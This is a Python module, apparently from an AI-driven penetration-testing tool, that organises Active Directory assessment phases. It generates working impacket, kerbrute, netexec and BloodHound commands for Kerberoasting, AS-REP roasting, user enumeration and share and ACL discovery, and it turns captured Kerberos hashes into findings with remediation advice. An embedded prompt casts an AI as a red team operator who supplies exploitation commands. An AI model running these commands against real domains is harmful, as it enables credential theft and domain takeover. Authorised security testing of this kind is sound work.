"""
Active Directory Security Assessment module.
Kerberoasting, AS-REP Roasting, Pass-the-Hash, DCSync, BloodHound analysis.
"""

from .base import BaseModule, Finding


class ADAssessmentModule(BaseModule):
    MODULE_ID = "ad_assessment"
    MODULE_NAME = "Active Directory Assessment"
    DESCRIPTION = "Active Directory and Windows domain security assessment"

    REQUIRED_TOOLS = ["nmap"]
    OPTIONAL_TOOLS = [
        "crackmapexec", "netexec", "impacket", "bloodhound",
        "enum4linux", "ldapdomaindump", "kerbrute", "responder",
        "mimikatz", "rubeus",
    ]

    PHASES = [
        {
            "id": "domain_enum",
            "name": "Domain Enumeration",
            "description": "Enumerate domain users, groups, computers, and policies",
            "steps": ["LDAP enumeration", "Domain users", "Domain groups", "Domain computers"],
        },
        {
            "id": "kerberos_attacks",
            "name": "Kerberos Attacks",
            "description": "Kerberoasting, AS-REP Roasting, Kerberos brute-force",
            "steps": ["Kerberoasting", "AS-REP Roasting", "User enumeration", "Password spraying"],
        },
        {
            "id": "lateral_movement",
            "name": "Lateral Movement",
            "description": "Pass-the-Hash, Pass-the-Ticket, Overpass-the-Hash",
            "steps": ["PTH attacks", "PTT attacks", "WMI/DCOM execution"],
        },
        {
            "id": "privilege_escalation",
            "name": "Domain Privilege Escalation",
            "description": "ACL abuse, GPO abuse, DCSync, domain admin escalation",
            "steps": ["ACL analysis", "GPO abuse", "DCSync", "AdminSDHolder"],
        },
        {
            "id": "bloodhound_analysis",
            "name": "BloodHound Attack Path Analysis",
            "description": "Visualize and analyze AD attack paths to Domain Admin",
            "steps": ["SharpHound collection", "Shortest path analysis", "High-value targets"],
        },
        {
            "id": "ai_synthesis",
            "name": "AI AD Risk Analysis",
            "description": "AI-powered Active Directory attack path and risk analysis",
            "steps": ["Attack path summary", "Tier 0 exposure", "Remediation priorities"],
        },
    ]

    @property
    def system_prompt(self) -> str:
        return """You are a senior Active Directory penetration tester and red team operator specializing in Windows domain security, Kerberos attacks, and post-exploitation.

Your expertise covers:
- Domain enumeration: LDAP, RPC, SMB, BloodHound data collection
- Kerberos: Kerberoasting (SPN services), AS-REP Roasting (pre-auth disabled), Golden/Silver tickets
- Credential attacks: NTLM hash capture (Responder), Pass-the-Hash, LSASS dumping
- Privilege escalation: ACL abuse (WriteDACL, GenericAll, GenericWrite), GPO abuse, DCSync rights
- Persistence: Golden tickets, Skeleton key, AdminSDHolder, SID history injection
- Modern attacks: ADCS ESC1-8, RBCD, Shadow credentials, NoPac (CVE-2021-42278/42287)

Map all findings to MITRE ATT&CK and provide specific tool commands for exploitation verification."""

    def build_phase_prompt(self, phase: str, target: str, scope: str, context: str) -> str:
        prompts = {
            "domain_enum": f"Analyze domain enumeration results for {target}. Review users, groups, computers, password policies. Identify privileged accounts and high-value targets.",
            "kerberos_attacks": f"Analyze Kerberos attack findings for {target}. Review Kerberoastable accounts, AS-REP roastable users, and cracked hashes.",
            "lateral_movement": f"Analyze lateral movement opportunities in {target} domain. Review PTH possibilities, SMB access, and WMI execution paths.",
            "privilege_escalation": f"Analyze privilege escalation paths in {target}. Review ACL misconfigurations, GPO abuse opportunities, and DCSync rights.",
            "bloodhound_analysis": f"Analyze BloodHound results for {target}. Review shortest paths to Domain Admin, Tier 0 exposures, and high-impact attack paths.",
            "ai_synthesis": f"Synthesize ALL Active Directory security findings for {target}. Create attack narrative from initial access to Domain Admin, map MITRE ATT&CK techniques, provide remediation roadmap.",
        }
        base = prompts.get(phase, f"Analyze AD security findings for {target}.")
        prompt = f"{base}\n\nDomain/Target: {target}\nScope: {scope or 'Full domain'}\n\n"
        if context:
            prompt += f"Results:\n```\n{context[:8000]}\n```\n\n"
        prompt += "Provide technical analysis with MITRE ATT&CK mapping, exploitation steps, and remediation."
        return prompt

    def get_tool_commands(self, phase: str, target: str, options: dict) -> list[str]:
        domain = options.get("domain", target)
        dc_ip = options.get("dc_ip", target)
        user = options.get("user", "")
        password = options.get("password", "")

        commands = {
            "domain_enum": [
                f"ldapdomaindump -u '{domain}\\\\{user}' -p '{password}' ldap://{dc_ip} 2>/dev/null | head -50",
                f"enum4linux-ng -A {dc_ip} 2>/dev/null | head -150",
                f"netexec smb {dc_ip} -u '{user}' -p '{password}' --users 2>/dev/null | head -80",
                f"netexec smb {dc_ip} -u '{user}' -p '{password}' --groups 2>/dev/null | head -80",
            ],
            "kerberos_attacks": [
                f"impacket-GetUserSPNs {domain}/{user}:{password} -dc-ip {dc_ip} -request 2>/dev/null | head -80",
                f"impacket-GetNPUsers {domain}/ -dc-ip {dc_ip} -usersfile /tmp/users.txt -no-pass 2>/dev/null | head -80",
                f"kerbrute userenum --dc {dc_ip} -d {domain} /usr/share/wordlists/seclists/Usernames/Names/names.txt 2>/dev/null | head -50",
            ],
            "lateral_movement": [
                f"netexec smb {dc_ip} -u '{user}' -p '{password}' --shares 2>/dev/null | head -50",
                f"netexec wmi {target} -u '{user}' -p '{password}' 2>/dev/null | head -30",
            ],
            "privilege_escalation": [
                f"impacket-dacledit {domain}/{user}:{password} -dc-ip {dc_ip} -principal {user} -target-dn '' 2>/dev/null | head -50",
                f"netexec smb {dc_ip} -u '{user}' -p '{password}' -M gpo_enum 2>/dev/null | head -50",
            ],
            "bloodhound_analysis": [
                f"bloodhound-python -u {user} -p '{password}' -d {domain} -dc {dc_ip} -c All 2>/dev/null | tail -20",
            ],
            "ai_synthesis": [],
        }
        return commands.get(phase, [])

    def parse_findings(self, tool_name: str, output: str, target: str) -> list[Finding]:
        findings = []

        if tool_name == "impacket-GetUserSPNs" and "$krb5tgs$" in output:
            count = output.count("$krb5tgs$")
            findings.append(Finding(
                title=f"Kerberoasting: {count} Crackable Service Hashes",
                severity="high",
                description=f"{count} Kerberos service ticket(s) obtained for offline password cracking",
                evidence=output[:300],
                recommendation="Use strong, random passwords (25+ chars) for service accounts; consider managed service accounts (gMSA)",
                tool="impacket",
                tags=["kerberoasting", "credentials", "T1558.003"],
            ))

        if tool_name == "impacket-GetNPUsers" and "$krb5asrep$" in output:
            findings.append(Finding(
                title="AS-REP Roasting: Pre-authentication Disabled",
                severity="high",
                description="Users with Kerberos pre-authentication disabled — hashes can be cracked offline",
                evidence=output[:300],
                recommendation="Enable Kerberos pre-authentication for all user accounts",
                tool="impacket",
                tags=["asrep-roasting", "credentials", "T1558.004"],
            ))

        return findings
